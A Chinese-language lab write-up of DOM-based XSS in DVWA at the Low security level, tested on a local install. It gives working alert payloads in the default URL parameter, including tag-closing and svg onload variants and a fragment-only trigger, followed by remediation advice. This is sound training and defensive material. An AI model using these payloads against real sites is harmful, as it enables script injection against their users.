# DVWA XSS (DOM) low

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_d/
Security Level: low（小皮面板部署）

# 请求

GET 提交，payload 拼在 default 参数里：

```http
GET /dvwa/vulnerabilities/xss_d/?default=<payload> HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
```

服务端源码（Low）：

```php
<?php
# No protections, anything goes
?>
```

**服务端零防护**。漏洞在前端 JS：页面里的脚本截取 URL 中 `default=` 之后的全部内容，
用 `document.write` 原样写进语言下拉框——payload 不经过任何处理就进了 DOM。

# payload
```
<script>alert(1)</script>
#→ 前端 JS 把它原样 document.write 进 <option>，浏览器解析执行弹窗，DOM XSS 确认
</option></script><script>alert(1)</script>         #闭合
#→ 注入值落在 <option> 属性/内容里，先用 </option>、</script> 闭合当前上下文跳出，再让 <script> 被浏览器当真正的标签解析
<svg/onload=alert(document.domain)>           #图片标签
#→ svg 的 onload 事件直接执行，弹窗显示 dvwa（document.domain）
```

# 关键响应
```text
页面语言下拉框出现注入内容 / 被闭合标签打断结构
alert(1) 弹窗；svg 版弹窗显示 dvwa
```

# 总结

- DOM XSS 与反射型的本质区别：拼接发生在**浏览器端**——服务端源码只有一句注释，但前端 JS 用 `document.write` 把 URL 参数原样写进 DOM，payload 根本不经过服务端处理。
- 甚至**纯 # 片段**（不发给服务端）都能触发：`?default=English#<script>alert(1)</script>`，抓包看请求里根本没有 payload——这是 DOM 型独有的特征。
- Low 关前端、服务端双双零防护，闭合上下文（`</option>`、`</script>`）只是为了绕开 <select>/<option> 的解析限制，让脚本以合法标签执行。
- 防御核心在**前端**：不要用 document.write 拼 DOM，参数要白名单化。

# 修复建议

1. **前端不用 document.write 拼接（根本修复）**：语言选项由服务端渲染，或用 `textContent` / `createElement` 安全写入 DOM。
2. **前端白名单**：JS 里校验 lang 只能是 English/French/German/Spanish，非法值直接回退默认。
3. **服务端同步校验**：default 参数白名单匹配，非法值重定向（High 关的服务端做法，但单独用会被 # 绕过，须配合前端）。
4. **CSP**：`script-src 'self'` 禁止内联脚本，document.write 写入的脚本不再执行。
5. **框架化**：Vue/React 等用模板渲染列表，天然规避手工拼接。